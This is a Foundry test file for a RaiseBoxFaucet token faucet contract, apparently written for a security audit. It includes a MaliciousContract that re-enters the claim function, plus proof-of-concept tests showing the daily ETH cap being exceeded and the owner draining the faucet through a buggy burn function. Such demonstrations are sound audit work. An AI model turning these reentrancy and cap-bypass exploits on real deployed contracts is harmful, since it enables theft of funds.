// SPDX-License-Identifier: SEE LICENSE IN LICENSE
pragma solidity ^0.8.30;

import {Test, console2} from "../lib/lib/forge-std/src/Test.sol";
import {RaiseBoxFaucet} from "../src/RaiseBoxFaucet.sol";
import {Ownable} from "@openzeppelin/contracts/access/Ownable.sol";
import {DeployRaiseboxContract} from "script/DeployRaiseBoxFaucet.s.sol";

import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";

contract MaliciousContract {
    RaiseBoxFaucet raiseBoxFaucet;

    constructor(address raiseBoxFaucetAddress) {
        raiseBoxFaucet = RaiseBoxFaucet(payable(raiseBoxFaucetAddress));
    }

    function attack() external {
        raiseBoxFaucet.claimFaucetTokens();
    }

    receive() external payable {
        raiseBoxFaucet.claimFaucetTokens();
    }
}

contract TestRaiseBoxFaucet is Test {
    RaiseBoxFaucet raiseBoxFaucet;
    DeployRaiseboxContract raiseBoxDeployer;

    // Test: Users
    address user1 = makeAddr("user1");
    address user2 = makeAddr("user2");
    address user3 = makeAddr("user3");
    address user4 = makeAddr("user4");
    address user5 = makeAddr("user5");
    address user6 = makeAddr("user6");
    address user7 = makeAddr("user 7");
    address user8 = makeAddr("user 8");
    address user9 = makeAddr("user 9");
    address user10 = makeAddr("user 10");
    address user11 = makeAddr("user 11");
    address user12 = makeAddr("user 12");

    address owner;
    address raiseBoxFaucetContractAddress;

    // test constants
    uint256 public constant INITIAL_SUPPLY_MINTED = 1000000000 * 10 ** 18;

    /**
     * @dev Helper function to simulate time passing since testing environment doesn't work as expected
     * @param duration_ amount of time to advanced, could be in days, hours, minutes or seconds. default is seconds*
     */
    function advanceBlockTime(uint256 duration_) internal {
        vm.warp(duration_);
        vm.roll(block.number + 1);
    }

    function setUp() public {
        owner = address(this);

        raiseBoxFaucet = new RaiseBoxFaucet("raiseboxtoken", "RB", 1000 * 10 ** 18, 0.005 ether, 0.5 ether);

        raiseBoxFaucetContractAddress = address(raiseBoxFaucet);

        raiseBoxDeployer = new DeployRaiseboxContract();

        vm.deal(raiseBoxFaucetContractAddress, 1 ether);
        vm.deal(owner, 100 ether);

        advanceBlockTime(3 days); // 3 days
    }

    function testClaimFaucetEthTooMuchGiven() public {
        // new contract with 0.4 eth drip limit
        raiseBoxFaucet = new RaiseBoxFaucet("raiseboxtoken", "RB", 1000 * 10 ** 18, 0.005 ether, 0.4 ether);
        vm.deal(address(raiseBoxFaucet), 10 ether);

        address faucetClaimer0 = makeAddr(string(abi.encodePacked(uint256(94))));
        vm.prank(faucetClaimer0);
        raiseBoxFaucet.claimFaucetTokens();
        advanceBlockTime(block.timestamp + 3 days); // 3 day

        uint256 sepEthDistributed = 0;
        for (uint256 i = 0; i < 99; i++) {
            address faucetClaimer = makeAddr(string(abi.encodePacked(uint256(i))));

            uint256 preBalance = faucetClaimer.balance;
            vm.prank(faucetClaimer);
            raiseBoxFaucet.claimFaucetTokens();
            console2.log("dailyDrips", raiseBoxFaucet.dailyDrips(), i);
            sepEthDistributed += faucetClaimer.balance - preBalance;
        }
        console2.log("sepEthDistributed", sepEthDistributed);
        address random = makeAddr("random");
        vm.prank(random);
        raiseBoxFaucet.claimFaucetTokens();
        console2.log("dailyDrips", raiseBoxFaucet.dailyClaimCount());

        // proves more than 0.4 eth was given out
        assertGt(sepEthDistributed, 0.4 ether);
    }

    function testClaimFaucetDoesntWorkAfter100Claims() public {
        advanceBlockTime(block.timestamp + 3 days); // 3 day
        for (uint256 i = 0; i < 102; i++) {
            address faucetClaimer = makeAddr(string(abi.encodePacked(uint256(i))));
            // console2.log("before", i, faucetClaimer, faucetClaimer.balance);
            vm.prank(faucetClaimer);
            raiseBoxFaucet.claimFaucetTokens();
            console2.log("dailyDrips", raiseBoxFaucet.dailyDrips(), i);
            // console2.log("dailydrips", raiseBoxFaucet.dailyDrips());

            // console2.log("after", i, faucetClaimer, faucetClaimer.balance);
            // console2.log("day", block.timestamp / 24 hours);
            advanceBlockTime(block.timestamp + 3 days); // 3 day
        }
    }

    function testClaimFaucetAfter100LimitInADayDoesntWorkNextTime() public {
        for (uint256 i = 0; i < 100; i++) {
            address faucetClaimer = makeAddr(string(abi.encodePacked(uint256(i))));
            // console2.log("before", i, faucetClaimer, faucetClaimer.balance);
            vm.prank(faucetClaimer);
            raiseBoxFaucet.claimFaucetTokens();
            console2.log("dailyClaim", raiseBoxFaucet.dailyClaimCount(), i);
            // console2.log("dailydrips", raiseBoxFaucet.dailyDrips());

            // console2.log("after", i, faucetClaimer, faucetClaimer.balance);
            // console2.log("day", block.timestamp / 24 hours);
        }
        console2.log("next day", block.timestamp / 24 hours);
        advanceBlockTime(block.timestamp + 3 days); // 1 day
        console2.log("next day", block.timestamp / 24 hours);
        address random = makeAddr("random");
        vm.prank(random);
        vm.expectRevert("RaiseBoxFaucet_DailyClaimLimitReached()");
        raiseBoxFaucet.claimFaucetTokens();
    }

    function testDuringEthPauseResetsDailyDripsOnSameDay() public {
        raiseBoxFaucet = new RaiseBoxFaucet("raiseboxtoken", "RB", 1000 * 10 ** 18, 0.005 ether, 0.4 ether);
        uint256 sepEthDistributed = 0;
        for (uint256 i = 0; i < 50; i++) {
            address faucetClaimer = makeAddr(string(abi.encodePacked(uint256(i))));
            // console2.log("before", i, faucetClaimer, faucetClaimer.balance);
            uint256 preBalance = faucetClaimer.balance;
            vm.prank(faucetClaimer);
            raiseBoxFaucet.claimFaucetTokens();
            console2.log("dailyClaim", raiseBoxFaucet.dailyDrips(), i);
            sepEthDistributed += faucetClaimer.balance - preBalance;
            // console2.log("dailydrips", raiseBoxFaucet.dailyDrips());

            // console2.log("after", i, faucetClaimer, faucetClaimer.balance);
            // console2.log("day", block.timestamp / 24 hours);
        }
        console2.log("pause eth drip");
        raiseBoxFaucet.toggleEthDripPause(true);
        address random = makeAddr("random");
        vm.prank(random);
        raiseBoxFaucet.claimFaucetTokens();
        console2.log("unpause eth drip");
        raiseBoxFaucet.toggleEthDripPause(false);
        for (uint256 i = 50; i < 99; i++) {
            address faucetClaimer = makeAddr(string(abi.encodePacked(uint256(i))));
            uint256 preBalance = faucetClaimer.balance;
            // console2.log("before", i, faucetClaimer, faucetClaimer.balance);
            vm.prank(faucetClaimer);
            raiseBoxFaucet.claimFaucetTokens();
            console2.log("dailyClaim", raiseBoxFaucet.dailyDrips(), i);
            sepEthDistributed += faucetClaimer.balance - preBalance;
            // console2.log("dailydrips", raiseBoxFaucet.dailyDrips());

            // console2.log("after", i, faucetClaimer, faucetClaimer.balance);
            // console2.log("day", block.timestamp / 24 hours);
        }
        console2.log("sepEthDistributed", sepEthDistributed);
    }

    function testReentrancyAttack() public {
        MaliciousContract maliciousContract = new MaliciousContract(raiseBoxFaucetContractAddress);
        maliciousContract.attack();
        assertEq(raiseBoxFaucet.balanceOf(address(maliciousContract)), 2 * raiseBoxFaucet.faucetDrip());
    }

    function testClaimWhen1000TokensLeft() public {
        // set contract token balance to 1000 tokens
        address key = raiseBoxFaucetContractAddress;
        uint256 mappingSlot = 0; // _balances is the first declared variable
        bytes32 slot = keccak256(abi.encode(key, uint256(mappingSlot)));
        vm.store(raiseBoxFaucetContractAddress, slot, bytes32(uint256(1000 ether)));

        vm.prank(user1);
        vm.expectRevert("RaiseBoxFaucet_InsufficientContractBalance()");
        raiseBoxFaucet.claimFaucetTokens();
    }

    function testOwnerCanSiphonWithBurnBug() public {
        // initial balances
        uint256 contractBefore = raiseBoxFaucet.balanceOf(address(raiseBoxFaucet));
        uint256 ownerBefore = raiseBoxFaucet.balanceOf(owner);

        // owner requests to "burn" a small amount
        uint256 amountToBurn = 1 * 10 ** 18;
        vm.prank(owner);
        raiseBoxFaucet.burnFaucetTokens(amountToBurn);

        // balances after the call
        uint256 contractAfter = raiseBoxFaucet.balanceOf(address(raiseBoxFaucet));
        uint256 ownerAfter = raiseBoxFaucet.balanceOf(owner);

        // PoC expectations for the bug:
        // - contract balance is drained (transferred entirely to owner before burning)
        // - owner ends up with (contractBefore - amountToBurn) additional tokens
        assertEq(contractAfter, 0);
        assertEq(ownerAfter, ownerBefore + (contractBefore - amountToBurn));
    }

    // PoC: calling admin functions that currently emit no events
    function test_noEventsForAdjustAndBurn() public {
        // call adjustDailyClaimLimit as owner
        vm.prank(owner);
        raiseBoxFaucet.adjustDailyClaimLimit(10, true);

        vm.prank(owner);
        raiseBoxFaucet.burnFaucetTokens(1 * 10 ** 18);

        // PoC expectations:
        // - dailyClaimLimit changed but no on-chain event was emitted to signal the change
        // - burnFaucetTokens moved tokens and burned only `amountToBurn`, and no FaucetBurned event was emitted
        //
        // To verify absence of events, run this test with verbose logs and inspect the transaction logs;
        // there will be no DailyClaimLimitAdjusted or FaucetBurned topics emitted.
    }

    event SepEthDonated(address indexed from, uint256 amount);

    function test_fallback_emits_on_zero_value_call_with_data() public {
        // expect SepEthDonated with 0 value
        vm.expectEmit(true, false, false, true);
        emit SepEthDonated(address(this), 0);

        // call with non-empty data and zero value -> triggers fallback()
        (bool ok,) = address(raiseBoxFaucet).call(hex"01");
        require(ok, "call failed");
    }

    function testClaimFaucetEthTooMuchGiven2() public {
        // new contract with 0.4 eth drip limit setup
        raiseBoxFaucet = new RaiseBoxFaucet("raiseboxtoken", "RB", 1000 * 10 ** 18, 0.005 ether, 0.4 ether);
        vm.deal(address(raiseBoxFaucet), 10 ether);

        // user94 made a claim earlier (3 days ago) which causes the problematic branch to run
        address faucetClaimer0 = makeAddr(string(abi.encodePacked(uint256(94))));
        vm.prank(faucetClaimer0);
        raiseBoxFaucet.claimFaucetTokens();
        advanceBlockTime(block.timestamp + 3 days);

        uint256 sepEthDistributed = 0;
        for (uint256 i = 0; i < 99; i++) {
            address faucetClaimer = makeAddr(string(abi.encodePacked(uint256(i))));
            uint256 preBalance = faucetClaimer.balance;
            vm.prank(faucetClaimer);
            raiseBoxFaucet.claimFaucetTokens();
            sepEthDistributed += faucetClaimer.balance - preBalance;
        }

        // After the buggy reset, more than the daily cap (0.4 ETH) was distributed
        assertGt(sepEthDistributed, 0.4 ether);
    }

    function testClaimWhenContractHasNoEth() public {
        // new contract with 0.4 eth drip limit setup
        raiseBoxFaucet = new RaiseBoxFaucet("raiseboxtoken", "RB", 1000 * 10 ** 18, 0.005 ether, 0.4 ether);
        // no ETH sent to contract

        address faucetClaimer = makeAddr(string(abi.encodePacked(uint256(1))));
        vm.prank(faucetClaimer);
        // vm.expectRevert("Faucet out of ETH");
        raiseBoxFaucet.claimFaucetTokens();
    }
}
